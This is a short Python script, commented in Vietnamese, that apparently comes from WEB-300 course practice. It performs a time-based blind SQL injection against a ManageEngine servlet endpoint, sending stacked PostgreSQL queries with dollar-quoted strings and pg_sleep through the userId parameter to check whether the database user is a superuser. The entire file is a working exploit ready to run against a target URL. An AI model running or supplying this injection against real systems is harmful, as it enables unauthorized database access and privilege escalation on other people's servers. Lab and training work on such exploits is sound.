#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Kiem tra tai khoan database cua ManageEngine co phai superuser hay khong.

Payload lay tu khoa hoc WEB-300:
    ;SELECT case when
       (SELECT current_setting($$is_superuser$$))=$$on$$
       then pg_sleep(5) end;--

Dau $$...$$ la dollar-quoted string cua PostgreSQL, tranh viec dau nhay bi
loc/ma hoa boi servlet.
"""

import argparse
import time

import httpx


ENDPOINT = "/servlet/AMUserResourcesSyncServlet"


def main():
    parser = argparse.ArgumentParser(description="ManageEngine is_superuser blind SQLi")
    parser.add_argument("-t", "--target", default="https://127.0.0.1:8443")
    parser.add_argument("--delay", type=int, default=5, help="pg_sleep seconds")
    parser.add_argument("--proxy", help="Vi du http://127.0.0.1:8080")
    args = parser.parse_args()

    sql = (
        "SELECT case when (SELECT current_setting($$is_superuser$$))"
        "=$$on$$ then pg_sleep(%d) end;" % args.delay
    )
    # userId=1;SQL;-- de ket thuc cau SELECT goc va comment phan con lai.
    payload = "1;%s--" % sql
    url = args.target.rstrip("/") + ENDPOINT
    params = {"ForMasRange": "1", "userId": payload}

    timeout = httpx.Timeout(max(20, args.delay + 15))
    with httpx.Client(verify=False, timeout=timeout, proxy=args.proxy) as client:
        start = time.monotonic()
        response = client.get(url, params=params)
        elapsed = time.monotonic() - start

    print(f"[*] GET {url}")
    print(f"[*] SQL: {sql}")
    print(f"[*] userId: {payload}")
    print(f"[*] HTTP {response.status_code}; body={response.text!r}")
    print(f"[*] Elapsed: {elapsed:.2f}s (sleep target: {args.delay}s)")

    if elapsed >= max(1.0, args.delay * 0.8):
        print("[+] is_superuser = on (PostgreSQL superuser confirmed)")
        return 0

    print("[-] Khong thay delay; co the may khong phai superuser hoac endpoint khac.")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
